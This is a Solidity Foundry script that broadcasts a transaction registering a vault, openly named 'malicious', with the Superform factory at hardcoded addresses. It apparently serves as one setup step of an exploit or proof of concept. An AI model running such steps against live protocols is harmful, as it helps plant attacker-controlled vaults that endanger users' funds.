// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";

/**
 * @title CreateSuperformSimple
 * @notice Creates a Superform for malicious vault - simple version without imports
 */
contract CreateSuperformSimple is Script {
    address constant SUPERFORM_FACTORY = 0xD85ec15A9F814D6173bF1a89273bFB3964aAdaEC;
    address constant MALICIOUS_VAULT = 0x3491966dfa58C710ceB4E1ED1e89d28337F545c7;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("Creating Superform for malicious vault...");
        console.log("Vault:", MALICIOUS_VAULT);
        console.log("Form Implementation ID: 0 (ERC4626Form)");
        
        // Create superform with formImplementationId = 0 (ERC4626Form)
        (bool success, bytes memory returnData) = SUPERFORM_FACTORY.call(
            abi.encodeWithSignature("createSuperform(uint32,address)", uint32(0), MALICIOUS_VAULT)
        );
        
        if (success && returnData.length >= 64) {
            (uint256 superformId, address superform) = abi.decode(returnData, (uint256, address));
            console.log("Superform created!");
            console.log("SuperformId:", superformId);
            console.log("Superform address:", superform);
            
            // Verify it exists
            (bool exists, bytes memory existsData) = SUPERFORM_FACTORY.staticcall(
                abi.encodeWithSignature("isSuperform(uint256)", superformId)
            );
            if (exists && existsData.length >= 32) {
                bool verified = abi.decode(existsData, (bool));
                console.log("Verified in factory:", verified);
            }
        } else {
            console.log("Failed to create superform:");
            console.logBytes(returnData);
        }
        
        vm.stopBroadcast();
    }
}






